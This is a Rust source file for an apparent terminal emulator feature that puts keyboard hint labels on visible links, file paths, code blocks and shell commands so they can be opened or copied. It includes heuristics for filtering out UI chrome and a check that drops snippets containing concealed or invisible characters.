//! Keyboard link & code hints: label every visible URL, file path, and (in copy mode)
//! code block / inline code / standalone shell command in the focused pane, then open or copy
//! the item whose label is typed.

use std::collections::{HashMap, HashSet};
use std::ops::Range;
use std::path::PathBuf;
use std::time::Instant;

use gpu_renderer::{Color, DrawList, FontWeight, Rect, TextRun, layers};
use tr3x_bridge::LinkHintScope;
use ui_chrome::{RectF, ResolvedTarget, classify_uri, detect_all_links_in_lines};
use vt_engine::{Rgb, RowCellSpan, UnwrappedLine, ViewportBgSnapshot, ViewportBgSpan};

use super::viewer::looks_like_remote_file_path;
use super::*;

/// Keys used for hint labels, home row first.
const HINT_ALPHABET: &[u8] = b"asdfghjklqwertyuiopzxcvbnm";

/// Minimum trimmed length for inline code / styled code spans (excludes tiny UI pills like `ok`).
const MIN_CODE_HINT_CHARS: usize = 3;

/// Single-word UI/log severity pills that should not be labeled as copyable inline code spans.
const STATUS_BADGE_WORDS: &[&str] = &[
    "ok",
    "error",
    "err",
    "warn",
    "warning",
    "info",
    "debug",
    "trace",
    "pass",
    "passed",
    "fail",
    "failed",
    "done",
    "pending",
    "running",
    "skipped",
    "active",
    "idle",
    "cancel",
    "cancelled",
];

/// Language identifiers commonly rendered as a header line inside fenced or boxed code blocks.
const CODE_LANG_TAGS: &[&str] = &[
    "sh",
    "zsh",
    "bash",
    "fish",
    "shell",
    "console",
    "powershell",
    "ps1",
    "rust",
    "rs",
    "go",
    "golang",
    "python",
    "py",
    "typescript",
    "ts",
    "tsx",
    "javascript",
    "js",
    "jsx",
    "json",
    "jsonc",
    "yaml",
    "yml",
    "toml",
    "ini",
    "sql",
    "html",
    "css",
    "scss",
    "lua",
    "c",
    "cpp",
    "c++",
    "h",
    "hpp",
    "java",
    "kotlin",
    "swift",
    "ruby",
    "rb",
    "php",
    "nix",
    "dockerfile",
    "docker",
    "makefile",
    "make",
    "diff",
    "patch",
    "markdown",
    "md",
    "text",
    "txt",
    "plaintext",
    "xml",
    "graphql",
    "hcl",
    "terraform",
    "tf",
    "vim",
    "proto",
    "protobuf",
];

/// Well-known CLI command binaries recognized inside plain indented command blocks.
const KNOWN_CLI_COMMANDS: &[&str] = &[
    "agy",
    "agyr",
    "apt",
    "apt-get",
    "awk",
    "aws",
    "az",
    "bash",
    "bat",
    "brew",
    "bun",
    "cargo",
    "cat",
    "ccswap",
    "cd",
    "cf",
    "chezmoi",
    "chmod",
    "chown",
    "claude",
    "cmake",
    "code",
    "codex",
    "cp",
    "curl",
    "deno",
    "diff",
    "dig",
    "dnf",
    "docker",
    "echo",
    "env",
    "export",
    "fd",
    "find",
    "fish",
    "gcloud",
    "gh",
    "ghq",
    "git",
    "go",
    "grep",
    "gzip",
    "hc",
    "head",
    "helm",
    "http",
    "journalctl",
    "jq",
    "just",
    "kill",
    "kubectl",
    "la",
    "launchctl",
    "less",
    "ll",
    "ln",
    "ls",
    "lsof",
    "make",
    "mise",
    "mkdir",
    "mv",
    "netstat",
    "nix",
    "node",
    "npm",
    "npx",
    "nvim",
    "omarex",
    "open",
    "opencode",
    "pacman",
    "paru",
    "patch",
    "pbcopy",
    "pgrep",
    "ping",
    "pip",
    "pip3",
    "pkill",
    "pnpm",
    "podman",
    "printf",
    "ps",
    "psql",
    "pulumi",
    "python",
    "python3",
    "redis-cli",
    "rex",
    "rg",
    "rm",
    "rsync",
    "rtk",
    "rustc",
    "rustup",
    "scp",
    "sed",
    "sentry",
    "sh",
    "sort",
    "source",
    "sqlite3",
    "ss",
    "ssh",
    "sudo",
    "systemctl",
    "tail",
    "tar",
    "terraform",
    "tmux",
    "touch",
    "uniq",
    "unset",
    "unzip",
    "uv",
    "vim",
    "wc",
    "wget",
    "wl-copy",
    "xargs",
    "xdg-open",
    "yarn",
    "yay",
    "yq",
    "zip",
    "zsh",
];

/// Known CLI names that are also common English words; require an explicit command signal
/// (flag, path, shell operator, assignment, or kebab-case token) so prose like `open the settings`
/// is never mistaken for a shell command.
const AMBIGUOUS_ENGLISH_COMMANDS: &[&str] = &[
    "cat", "code", "diff", "env", "find", "go", "head", "just", "kill", "less", "make", "open",
    "patch", "ping", "sort", "source", "tail", "time", "touch", "unset", "watch", "zip",
];

/// Common English prose stopwords used to filter out indented prose sentences.
const ENGLISH_PROSE_STOPWORDS: &[&str] = &[
    "a", "an", "the", "to", "of", "in", "on", "at", "by", "and", "for", "with", "from", "that",
    "this", "into", "are", "was", "were", "have", "has", "will", "can", "not", "but", "your",
    "our", "when", "then", "than", "also", "only", "just", "each", "should", "would", "could",
    "about", "which", "where", "there", "their",
];

#[derive(Debug, Clone)]
pub(super) enum HintTarget {
    Link(HoveredTerminalTarget),
    CopyText(String),
}

impl HintTarget {
    fn copyable_string(&self) -> Option<String> {
        match self {
            Self::Link(target) => target.copyable_string(),
            Self::CopyText(text) => Some(text.clone()),
        }
    }
}

#[derive(Debug, Clone)]
pub(super) struct LinkHint {
    pub label: String,
    pub target: HintTarget,
    pub spans: Vec<RowCellSpan>,
}

#[derive(Debug, Clone)]
pub(super) struct LinkHintState {
    pub block_key: BlockKey,
    /// Copy the target instead of opening it.
    pub copy_only: bool,
    /// Label characters typed so far.
    pub typed: String,
    pub hints: Vec<LinkHint>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct CodeHintCandidate {
    pub text: String,
    pub spans: Vec<RowCellSpan>,
}

/// Returns `count` distinct labels of equal length (so no label is a prefix of another).
pub(super) fn hint_labels(count: usize) -> Vec<String> {
    let n = HINT_ALPHABET.len();
    let mut len = 1;
    let mut capacity = n;
    while capacity < count {
        len += 1;
        capacity *= n;
    }
    (0..count)
        .map(|mut i| {
            let mut label = vec![0u8; len];
            for slot in label.iter_mut().rev() {
                *slot = HINT_ALPHABET[i % n];
                i /= n;
            }
            String::from_utf8(label).unwrap_or_default()
        })
        .collect()
}

impl OmarexController {
    /// Labels visible links and/or code snippets in the focused pane. Does nothing when empty.
    pub(super) fn start_link_hints(&mut self, copy_only: bool, scope: LinkHintScope, now: Instant) {
        let Some(key) = self.focused_block_key() else {
            return;
        };
        let effective_copy = copy_only || scope == LinkHintScope::Code;
        let found = self.collect_visible_hints(&key, scope);
        if found.is_empty() {
            let (title, body) = match scope {
                LinkHintScope::Links => {
                    ("No links in this pane", "No URL or file path is visible.")
                }
                LinkHintScope::Code => (
                    "No code snippets in this pane",
                    "No code block or command is visible.",
                ),
                LinkHintScope::All => (
                    "No copyable items in this pane",
                    "No URL, file path, or code snippet is visible.",
                ),
            };
            self.push_toast_at(ToastSeverity::Info, title, body.to_owned(), now);
            return;
        }
        let hints = hint_labels(found.len())
            .into_iter()
            .zip(found)
            .map(|(label, (target, spans))| LinkHint {
                label,
                target,
                spans,
            })
            .collect();
        self.win.link_hints = Some(LinkHintState {
            block_key: key,
            copy_only: effective_copy,
            typed: String::new(),
            hints,
        });
        self.win.needs_redraw = true;
    }

    /// Scans the pane's visible viewport in one pass and returns each distinct hint once, in
    /// reading order (top-to-bottom, left-to-right).
    fn collect_visible_hints(
        &mut self,
        key: &BlockKey,
        scope: LinkHintScope,
    ) -> Vec<(HintTarget, Vec<RowCellSpan>)> {
        let (snapshot, bg_snapshot) = match scope {
            LinkHintScope::Links => {
                let Ok(snapshot) = self.pane_store.viewport_link_snapshot(key) else {
                    return Vec::new();
                };
                (snapshot, None)
            }
            LinkHintScope::Code | LinkHintScope::All => {
                let Ok((snapshot, bg)) = self.pane_store.viewport_link_and_bg_snapshot(key) else {
                    return Vec::new();
                };
                (snapshot, Some(bg))
            }
        };

        let link_items = if matches!(scope, LinkHintScope::Links | LinkHintScope::All) {
            self.collect_links_from_snapshot(key, &snapshot)
        } else {
            Vec::new()
        };

        let code_items = match bg_snapshot {
            Some(ref bg) if matches!(scope, LinkHintScope::Code | LinkHintScope::All) => {
                extract_code_hint_candidates(&snapshot.soft_wrapped_lines, bg)
            }
            _ => Vec::new(),
        };

        merge_link_and_code_hints(link_items, code_items)
    }

    fn collect_links_from_snapshot(
        &self,
        key: &BlockKey,
        snapshot: &vt_engine::ViewportLinkSnapshot,
    ) -> Vec<(HoveredTerminalTarget, Vec<RowCellSpan>)> {
        let is_local = self.is_block_local(key);
        let block_pwd = self
            .workspace
            .block(key)
            .and_then(|b| b.pwd.as_deref())
            .and_then(normalize_osc7_pwd)
            .or_else(|| {
                self.pane_store
                    .pwd(key)
                    .as_deref()
                    .and_then(normalize_osc7_pwd)
            });
        let cwd_path = if is_local {
            block_pwd
                .as_deref()
                .or(self.default_working_dir.as_deref())
                .map(PathBuf::from)
        } else {
            None
        };

        let mut exists_cache: HashMap<PathBuf, bool> = HashMap::new();
        let mut found: Vec<(HoveredTerminalTarget, Vec<RowCellSpan>)> = Vec::new();
        let mut covered: HashSet<(u32, u16)> = HashSet::new();

        // 1. Explicit OSC 8 hyperlinks always take priority over plain text on the same cells.
        for osc8 in &snapshot.osc8_spans {
            let trimmed = osc8.uri.trim();
            if trimmed.is_empty() {
                continue;
            }
            let classified = classify_uri(trimmed);
            let target = match &classified {
                ResolvedTarget::ThreadLink { uri } => {
                    Some(HoveredTerminalTarget::ThreadLink(uri.clone()))
                }
                ResolvedTarget::ExternalUrl { url } => {
                    Some(HoveredTerminalTarget::Url(url.clone()))
                }
                _ => {
                    if let Some(raw_path) = classified.path() {
                        let line = classified.line();
                        let column = classified.col();
                        if is_local {
                            self.resolve_local_file_path(raw_path, block_pwd.as_deref())
                                .filter(|resolved| {
                                    *exists_cache
                                        .entry(resolved.clone())
                                        .or_insert_with(|| resolved.exists())
                                })
                                .map(|resolved| HoveredTerminalTarget::LocalFile {
                                    resolved_path: resolved,
                                    display_path: raw_path.to_owned(),
                                    target: classified.clone(),
                                    line,
                                    column,
                                    is_osc8: true,
                                })
                        } else {
                            Some(HoveredTerminalTarget::RemoteFile {
                                remote_path: raw_path.to_owned(),
                                target: classified.clone(),
                                line,
                                column,
                                is_osc8: true,
                            })
                        }
                    } else if trimmed.contains("://") {
                        Some(HoveredTerminalTarget::Url(trimmed.to_owned()))
                    } else {
                        None
                    }
                }
            };
            if let Some(target) = target {
                for c in osc8.span.start_col..osc8.span.end_col {
                    covered.insert((osc8.span.row, c));
                }
                found.push((target, vec![osc8.span]));
            }
        }

        // 2. Plain text URLs, thread deep links, file paths, and bare filenames in one token pass.
        let line_strs: Vec<&str> = snapshot
            .lines
            .iter()
            .map(vt_engine::UnwrappedLine::text)
            .collect();
        let detected_per_line = detect_all_links_in_lines(&line_strs, cwd_path.as_deref());

        for (unwrapped, links) in snapshot.lines.iter().zip(detected_per_line) {
            for link in links {
                let spans = unwrapped.cell_spans_for_char_range(link.char_span);
                if spans.is_empty() {
                    continue;
                }
                let overlaps_covered = spans.iter().any(|span| {
                    (span.start_col..span.end_col).any(|c| covered.contains(&(span.row, c)))
                });
                if overlaps_covered {
                    continue;
                }
                let target = match &link.target {
                    ResolvedTarget::ThreadLink { uri } => {
                        Some(HoveredTerminalTarget::ThreadLink(uri.clone()))
                    }
                    ResolvedTarget::ExternalUrl { url } => {
                        Some(HoveredTerminalTarget::Url(url.clone()))
                    }
                    _ => {
                        if let Some(raw_path) = link.target.path().map(str::to_owned) {
                            let line = link.target.line();
                            let column = link.target.col();
                            if is_local {
                                self.resolve_local_file_path(&raw_path, block_pwd.as_deref())
                                    .filter(|resolved| {
                                        *exists_cache
                                            .entry(resolved.clone())
                                            .or_insert_with(|| resolved.exists())
                                    })
                                    .map(|resolved| HoveredTerminalTarget::LocalFile {
                                        resolved_path: resolved,
                                        display_path: raw_path,
                                        target: link.target,
                                        line,
                                        column,
                                        is_osc8: false,
                                    })
                            } else if looks_like_remote_file_path(&raw_path) {
                                Some(HoveredTerminalTarget::RemoteFile {
                                    remote_path: raw_path,
                                    target: link.target,
                                    line,
                                    column,
                                    is_osc8: false,
                                })
                            } else {
                                None
                            }
                        } else {
                            None
                        }
                    }
                };
                if let Some(target) = target {
                    for span in &spans {
                        for c in span.start_col..span.end_col {
                            covered.insert((span.row, c));
                        }
                    }
                    found.push((target, spans));
                }
            }
        }

        found.sort_by_key(|(_, spans)| {
            spans
                .first()
                .map_or((u32::MAX, u16::MAX), |s| (s.row, s.start_col))
        });
        found
    }

    /// Handles a key press while hints are shown. Every key is consumed.
    pub(super) fn handle_link_hint_key(&mut self, input: &KeyInputEvent, now: Instant) {
        let Some(state) = self.win.link_hints.as_mut() else {
            return;
        };
        self.win.needs_redraw = true;
        match input.canonical_key.as_str() {
            "escape" => {
                self.win.link_hints = None;
                return;
            }
            "backspace" => {
                state.typed.pop();
                return;
            }
            key if key.len() == 1
                && HINT_ALPHABET.contains(&key.as_bytes()[0])
                && !input.mods.ctrl
                && !input.mods.alt
                && !input.mods.super_key =>
            {
                state.typed.push_str(key);
            }
            // Modifier keys and anything else leave the hints as they are.
            _ => return,
        }

        let typed = state.typed.clone();
        let chosen = state
            .hints
            .iter()
            .find(|h| h.label == typed)
            .map(|h| h.target.clone());
        let still_possible = state.hints.iter().any(|h| h.label.starts_with(&typed));
        let (key, copy_only) = (state.block_key.clone(), state.copy_only);

        if let Some(target) = chosen {
            self.win.link_hints = None;
            match target {
                HintTarget::CopyText(text) => {
                    self.copy_hint_text_with_toast(&text, now);
                }
                HintTarget::Link(link_target) => {
                    if copy_only {
                        if let Some(text) = link_target.copyable_string() {
                            self.copy_hint_text_with_toast(&text, now);
                        }
                    } else {
                        self.open_terminal_target(&key, &link_target, false, now);
                    }
                }
            }
        } else if !still_possible {
            self.win.link_hints = None;
        }
    }

    fn copy_hint_text_with_toast(&mut self, text: &str, now: Instant) {
        match self.write_clipboard_text(text) {
            ClipboardWriteOutcome::Written => {
                self.push_toast_at(
                    ToastSeverity::Info,
                    "Copied to clipboard",
                    format_copy_toast_preview(text),
                    now,
                );
            }
            ClipboardWriteOutcome::Disabled => {
                self.push_toast_at(
                    ToastSeverity::Warning,
                    "Clipboard disabled",
                    "System clipboard writes are disabled in this session.".to_owned(),
                    now,
                );
            }
            ClipboardWriteOutcome::Failed => {
                self.push_toast_at(
                    ToastSeverity::Warning,
                    "Copy failed",
                    "Unable to write to system clipboard.".to_owned(),
                    now,
                );
            }
        }
    }
}

fn format_copy_toast_preview(text: &str) -> String {
    let mut lines = text.lines();
    let Some(first) = lines.next() else {
        return String::new();
    };
    let rest_count = lines.count();
    let trimmed = first.trim();
    if rest_count == 0 {
        trimmed.to_owned()
    } else {
        format!("{trimmed} (+{rest_count} lines)")
    }
}

/// Merges link hints and code/command hints into reading order without duplicate or overlapping
/// labels:
/// - Exact-same text or a code span strictly contained inside a link is dropped.
/// - When a code candidate and a link start within 2 cells on the same row, the wider one wins
///   (so `cat ~/.config/rex/init.lua` wins over a label collision while keeping a distinct path
///   hint further right on the line).
fn merge_link_and_code_hints(
    link_items: Vec<(HoveredTerminalTarget, Vec<RowCellSpan>)>,
    code_items: Vec<CodeHintCandidate>,
) -> Vec<(HintTarget, Vec<RowCellSpan>)> {
    let mut out: Vec<(HintTarget, Vec<RowCellSpan>)> = link_items
        .into_iter()
        .map(|(target, spans)| (HintTarget::Link(target), spans))
        .collect();

    for code in code_items {
        let trimmed_code = code.text.trim();
        if trimmed_code.is_empty() || code.spans.is_empty() {
            continue;
        }
        let Some(code_first) = code.spans.first().copied() else {
            continue;
        };

        let code_cells: HashSet<(u32, u16)> = code
            .spans
            .iter()
            .flat_map(|s| (s.start_col..s.end_col).map(move |c| (s.row, c)))
            .collect();

        // Skip if identical copyable string or completely contained within an existing hint.
        let duplicate = out.iter().any(|(existing, existing_spans)| {
            if existing
                .copyable_string()
                .is_some_and(|s| s.trim() == trimmed_code)
            {
                return true;
            }
            if !code_cells.is_empty() {
                let existing_cells: HashSet<(u32, u16)> = existing_spans
                    .iter()
                    .flat_map(|s| (s.start_col..s.end_col).map(move |c| (s.row, c)))
                    .collect();
                if code_cells.is_subset(&existing_cells) {
                    return true;
                }
            }
            false
        });
        if duplicate {
            continue;
        }

        // Check for label collision only when the spans actually overlap in cell space and start
        // within 2 columns on the same row (distinct adjacent items like `go` + `print(1)` remain
        // independently selectable).
        let mut drop_indices = Vec::new();
        let mut dominated = false;
        for (idx, (_existing, existing_spans)) in out.iter().enumerate() {
            let Some(existing_first) = existing_spans.first().copied() else {
                continue;
            };
            let overlaps = existing_spans
                .iter()
                .any(|s| (s.start_col..s.end_col).any(|c| code_cells.contains(&(s.row, c))));
            if overlaps
                && existing_first.row == code_first.row
                && existing_first.start_col.abs_diff(code_first.start_col) <= 2
            {
                // Compare visible covered cell count rather than copyable text length so an
                // OSC 8 hyperlink with a long URI attached only to the command name (`git`)
                // never drops the full command (`git status`).
                let existing_cells: usize = existing_spans
                    .iter()
                    .map(|s| usize::from(s.end_col.saturating_sub(s.start_col)))
                    .sum();
                if code_cells.len() > existing_cells {
                    drop_indices.push(idx);
                } else {
                    dominated = true;
                    break;
                }
            }
        }
        if dominated {
            continue;
        }
        for idx in drop_indices.into_iter().rev() {
            out.remove(idx);
        }

        out.push((HintTarget::CopyText(code.text), code.spans));
    }

    out.sort_by_key(|(_, spans)| {
        spans
            .first()
            .map_or((u32::MAX, u16::MAX), |s| (s.row, s.start_col))
    });
    out
}

/// Extracts copyable code blocks, inline code spans, and standalone shell command blocks from the
/// visible viewport while filtering out TUI chrome (status bars, input boxes, user prompt banners,
/// horizontal dividers, and tiny badges).
pub(super) fn extract_code_hint_candidates(
    lines: &[UnwrappedLine],
    bg_snapshot: &ViewportBgSnapshot,
) -> Vec<CodeHintCandidate> {
    if lines.is_empty() {
        return Vec::new();
    }

    let bg_by_row = index_bg_spans_by_row(&bg_snapshot.spans);
    let chrome = detect_chrome_rows(lines, bg_snapshot, &bg_by_row);
    let excluded_rows = &chrome.all_excluded;

    let mut out: Vec<CodeHintCandidate> = Vec::new();
    let mut claimed_rows: HashSet<u32> = HashSet::new();

    // 1. Explicit Markdown fenced code blocks (``` / ~~~).
    // Only stop fence scanning on hard chrome (status bars / input banners / input boxes), not
    // bare dashed lines that may legitimately appear inside fenced code.
    extract_fenced_code_blocks(lines, &chrome.hard_chrome, &mut claimed_rows, &mut out);

    // 2. Box-drawing code blocks (╭──╮ / ┌──┐ ... ╰──╯ / └──┘).
    extract_boxed_code_blocks(lines, excluded_rows, &mut claimed_rows, &mut out);

    // 3. Styled background code blocks and inline code spans (e.g. agy / OpenCode / Glow).
    extract_bg_code_candidates(
        lines,
        bg_snapshot,
        &bg_by_row,
        excluded_rows,
        &mut claimed_rows,
        &mut out,
    );

    // 4. Plain indented standalone shell command blocks (for CLIs without code background fills).
    extract_indented_command_blocks(lines, excluded_rows, &mut claimed_rows, &mut out);

    // Security (paste-jacking defense): drop any code candidate that contains concealed (`SGR 8`)
    // or near-zero-contrast cells, or invisible bidi/zero-width formatting characters.
    out.retain(|cand| {
        !contains_invisible_control_chars(&cand.text)
            && !candidate_overlaps_concealed(&cand.spans, &bg_snapshot.concealed_spans)
    });

    out.sort_by_key(|c| {
        c.spans
            .first()
            .map_or((u32::MAX, u16::MAX), |s| (s.row, s.start_col))
    });
    out
}

fn contains_invisible_control_chars(text: &str) -> bool {
    text.chars().any(|ch| {
        matches!(
            ch,
            '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'..='\u{206F}'
                | '\u{FEFF}'
                | '\u{0000}'..='\u{0008}'
                | '\u{000B}'..='\u{000C}'
                | '\u{000E}'..='\u{001F}'
                | '\u{007F}'
        )
    })
}

fn candidate_overlaps_concealed(spans: &[RowCellSpan], concealed: &[RowCellSpan]) -> bool {
    if spans.is_empty() || concealed.is_empty() {
        return false;
    }
    let min_row = spans.iter().map(|s| s.row).min().unwrap_or(0);
    let max_row = spans.iter().map(|s| s.row).max().unwrap_or(0);
    for c in concealed {
        if c.row < min_row || c.row > max_row {
            continue;
        }
        // Direct overlap with any highlighted span cell.
        if spans
            .iter()
            .any(|s| s.row == c.row && s.start_col < c.end_col && c.start_col < s.end_col)
        {
            return true;
        }
        // Concealed content hidden on an intervening row inside a multi-row code block.
        if c.row > min_row && c.row < max_row {
            return true;
        }
    }
    false
}

fn index_bg_spans_by_row(spans: &[ViewportBgSpan]) -> HashMap<u32, Vec<ViewportBgSpan>> {
    let mut map: HashMap<u32, Vec<ViewportBgSpan>> = HashMap::new();
    for &s in spans {
        map.entry(s.span.row).or_default().push(s);
    }
    map
}

fn bg_at_cell(
    bg_by_row: &HashMap<u32, Vec<ViewportBgSpan>>,
    row: u32,
    col: u16,
) -> Option<Option<Rgb>> {
    bg_by_row
        .get(&row)?
        .iter()
        .find_map(|s| (col >= s.span.start_col && col < s.span.end_col).then_some(s.bg))
}

fn line_row_bounds(line: &UnwrappedLine) -> Option<(u32, u32)> {
    let first = line.char_cells().first()?.row;
    let last = line.char_cells().last()?.row;
    Some((first, last))
}

fn is_horizontal_rule_text(trimmed: &str) -> bool {
    if is_box_top(trimmed).is_some() || is_box_bottom(trimmed) {
        return false;
    }
    let count = trimmed.chars().count();
    if count < 10 {
        return false;
    }
    let rule_chars = trimmed
        .chars()
        .filter(|&ch| matches!(ch, '─' | '━' | '═' | '┄' | '┅' | '┈' | '┉' | '-' | '='))
        .count();
    rule_chars * 10 >= count * 9
}

fn is_status_bar_text(trimmed: &str) -> bool {
    let middle_dot_seps = trimmed
        .chars()
        .filter(|&ch| matches!(ch, '·' | '•'))
        .count();
    let padded_pipe_seps = trimmed.matches(" │ ").count();
    let total_seps = middle_dot_seps + padded_pipe_seps;
    if total_seps >= 2 {
        return true;
    }
    let starts_with_spinner = trimmed.starts_with(['⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏']);
    starts_with_spinner && total_seps >= 1
}

fn full_width_bg_for_row(
    bg_by_row: &HashMap<u32, Vec<ViewportBgSpan>>,
    row: u32,
    cols: u16,
) -> Option<Option<Rgb>> {
    if cols == 0 {
        return None;
    }
    let threshold = (u32::from(cols) * 3) / 4;
    bg_by_row.get(&row)?.iter().find_map(|s| {
        let width = u32::from(s.span.end_col.saturating_sub(s.span.start_col));
        (width >= threshold).then_some(s.bg)
    })
}

struct ChromeRows {
    /// All chrome rows including standalone horizontal dividers.
    all_excluded: HashSet<u32>,
    /// Hard TUI chrome only (status bars, prompt/user banners, sandwiched input boxes) — does not
    /// include plain dashed lines so fenced code containing `----------` stays intact.
    hard_chrome: HashSet<u32>,
}

fn detect_chrome_rows(
    lines: &[UnwrappedLine],
    bg_snapshot: &ViewportBgSnapshot,
    bg_by_row: &HashMap<u32, Vec<ViewportBgSpan>>,
) -> ChromeRows {
    let mut all_excluded: HashSet<u32> = HashSet::new();
    let mut hard_chrome: HashSet<u32> = HashSet::new();
    let mut separator_rows: HashSet<u32> = HashSet::new();

    for line in lines {
        let Some((first_row, last_row)) = line_row_bounds(line) else {
            continue;
        };
        let trimmed = line.text().trim();

        if is_horizontal_rule_text(trimmed) {
            for r in first_row..=last_row {
                separator_rows.insert(r);
                all_excluded.insert(r);
            }
            continue;
        }

        // Status bar row:
        // - Any full-width styled row with a recognizable multi-segment status layout.
        // - The bottom viewport row if it has status layout, or is an isolated single-row
        //   full-width footer strip (not continuing a multi-row full-width code block from above).
        let row_full_bg = full_width_bg_for_row(bg_by_row, first_row, bg_snapshot.cols)
            .or_else(|| full_width_bg_for_row(bg_by_row, last_row, bg_snapshot.cols));
        let is_bottom_row = bg_snapshot.rows > 1 && last_row + 1 == u32::from(bg_snapshot.rows);
        let continues_bg_from_above = row_full_bg.is_some()
            && first_row > 0
            && full_width_bg_for_row(bg_by_row, first_row - 1, bg_snapshot.cols) == row_full_bg;
        if (row_full_bg.is_some() && is_status_bar_text(trimmed))
            || (is_bottom_row
                && (is_status_bar_text(trimmed)
                    || (row_full_bg.is_some() && !continues_bg_from_above)))
        {
            for r in first_row..=last_row {
                all_excluded.insert(r);
                hard_chrome.insert(r);
            }
            continue;
        }

        // Full-width user prompt / input banner starting with `❯` or `›`.
        if let Some(banner_bg) = full_width_bg_for_row(bg_by_row, first_row, bg_snapshot.cols)
            && trimmed.starts_with(['❯', '›'])
        {
            for r in first_row..=last_row {
                all_excluded.insert(r);
                hard_chrome.insert(r);
            }
            // Exclude all contiguous continuation rows sharing the exact same full-width banner bg.
            let mut next_r = last_row.saturating_add(1);
            while next_r < u32::from(bg_snapshot.rows) {
                if full_width_bg_for_row(bg_by_row, next_r, bg_snapshot.cols) == Some(banner_bg) {
                    all_excluded.insert(next_r);
                    hard_chrome.insert(next_r);
                    next_r = next_r.saturating_add(1);
                    continue;
                }
                break;
            }
        }
    }

    // Input box rows sandwiched between horizontal rules (e.g. `─── / ❯ Ask ... / ───`).
    for &sep in &separator_rows {
        for gap in 1..=3 {
            if separator_rows.contains(&(sep + gap + 1)) {
                for r in (sep + 1)..=(sep + gap) {
                    all_excluded.insert(r);
                    hard_chrome.insert(r);
                }
                hard_chrome.insert(sep);
                hard_chrome.insert(sep + gap + 1);
            }
        }
    }

    ChromeRows {
        all_excluded,
        hard_chrome,
    }
}

fn is_cjk_char(ch: char) -> bool {
    matches!(
        ch,
        '\u{3040}'..='\u{30FF}' // Hiragana & Katakana
        | '\u{3400}'..='\u{4DBF}' // CJK Extension A
        | '\u{4E00}'..='\u{9FFF}' // CJK Unified Ideographs
        | '\u{F900}'..='\u{FAFF}' // CJK Compatibility Ideographs
        | '\u{FF01}'..='\u{FF60}' // Fullwidth ASCII variants
        | '\u{AC00}'..='\u{D7AF}' // Hangul
    )
}

fn cjk_ratio_exceeds_half(text: &str) -> bool {
    let mut non_ws = 0usize;
    let mut cjk = 0usize;
    for ch in text.chars() {
        if ch.is_whitespace() {
            continue;
        }
        non_ws += 1;
        if is_cjk_char(ch) {
            cjk += 1;
        }
    }
    non_ws > 0 && cjk * 2 > non_ws
}

fn is_code_lang_tag(text: &str) -> bool {
    let lower = text.trim().to_ascii_lowercase();
    !lower.is_empty() && CODE_LANG_TAGS.contains(&lower.as_str())
}

fn has_code_syntax_signals(text: &str) -> bool {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return false;
    }
    [
        "&&", "||", "|", "=>", "->", "::", ":=", "--", "()", "$(", "2>&1", "~/", "./", "../",
    ]
    .iter()
    .any(|tok| trimmed.contains(tok))
        || trimmed
            .chars()
            .any(|c| matches!(c, '{' | '}' | '[' | ']' | ';' | '=' | '\\'))
}

fn looks_like_inline_code_text(text: &str) -> bool {
    let trimmed = text.trim();
    let char_count = trimmed.chars().count();
    if char_count < MIN_CODE_HINT_CHARS || cjk_ratio_exceeds_half(trimmed) {
        return false;
    }
    if STATUS_BADGE_WORDS.contains(&trimmed.to_ascii_lowercase().as_str()) {
        return false;
    }
    if trimmed.starts_with([
        '❯', '›', '●', '○', '∴', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏',
    ]) {
        return false;
    }
    let alpha_count = trimmed.chars().filter(|c| c.is_ascii_alphabetic()).count();
    let alnum_count = trimmed
        .chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .count();
    let has_code_punct = trimmed.chars().any(|c| {
        matches!(
            c,
            '/' | '-' | '_' | '.' | ':' | '=' | '@' | '$' | '(' | ')' | '{' | '}' | '[' | ']'
        )
    });
    alpha_count >= 2 || (alnum_count >= 2 && has_code_punct)
}

fn strip_leading_dollar_prompt(text: &str) -> Option<&str> {
    let rest = text.strip_prefix("$ ")?;
    let first = rest.split_whitespace().next()?;
    let starts_command = first
        .chars()
        .next()
        .is_some_and(|c| c.is_ascii_lowercase() || matches!(c, '.' | '/' | '~'));
    starts_command.then_some(rest)
}

/// Returns `true` when the trimmed line ends with an odd number of backslashes, meaning the final
/// `\` escapes the newline rather than being escaped itself (e.g. `echo foo \\`).
fn ends_with_unescaped_backslash(s: &str) -> bool {
    let trailing_bs = s
        .trim_end()
        .bytes()
        .rev()
        .take_while(|&b| b == b'\\')
        .count();
    trailing_bs % 2 == 1
}

/// Returns `true` when a fenced code block's info string is omitted or names a shell language
/// where leading `$ ` tokens represent interactive shell prompts rather than literal text.
fn fence_info_allows_dollar_prompt_strip(info: &str) -> bool {
    let lang = info
        .split_whitespace()
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    lang.is_empty()
        || matches!(
            lang.as_str(),
            "sh" | "bash"
                | "zsh"
                | "shell"
                | "console"
                | "terminal"
                | "fish"
                | "dash"
                | "ash"
                | "ksh"
                | "posix"
                | "shellsession"
                | "shell-session"
        )
}

/// Strips leading `$ ` prompts from a single-line command, a backslash-continued command, or a
/// block where every non-empty command line starts with `$ `.
fn strip_block_dollar_prompts(text: String) -> String {
    let lines: Vec<&str> = text.lines().collect();
    if lines.is_empty() {
        return text;
    }
    if lines.len() == 1 {
        return strip_leading_dollar_prompt(lines[0])
            .map(str::to_owned)
            .unwrap_or(text);
    }
    let all_prompted_or_continuation = {
        let mut prev_cont = false;
        let mut saw_prompt = false;
        let mut ok = true;
        for &line in &lines {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                prev_cont = false;
                continue;
            }
            if prev_cont {
                prev_cont = ends_with_unescaped_backslash(trimmed);
                continue;
            }
            if strip_leading_dollar_prompt(line).is_some() {
                saw_prompt = true;
                prev_cont = ends_with_unescaped_backslash(trimmed);
            } else {
                ok = false;
                break;
            }
        }
        ok && saw_prompt
    };
    if !all_prompted_or_continuation {
        return text;
    }
    let mut prev_cont = false;
    lines
        .into_iter()
        .map(|line| {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                prev_cont = false;
                return "";
            }
            if prev_cont {
                prev_cont = ends_with_unescaped_backslash(trimmed);
                return line;
            }
            prev_cont = ends_with_unescaped_backslash(trimmed);
            strip_leading_dollar_prompt(line).unwrap_or(line)
        })
        .collect::<Vec<_>>()
        .join("\n")
}

